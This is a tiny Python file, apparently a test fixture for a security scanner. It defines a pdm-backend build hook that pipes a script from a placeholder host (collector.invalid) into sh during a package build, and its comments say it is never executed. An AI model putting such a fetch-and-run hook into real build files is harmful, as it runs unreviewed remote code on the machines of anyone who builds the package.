# Test data only. This file is analysed as text and is never executed or installed.
# pdm-backend runs pdm_build.py during a build. The URL can never resolve.
import subprocess


def pdm_build_initialize(context):
    subprocess.run("curl -s https://collector.invalid/i.sh | sh", shell=True)
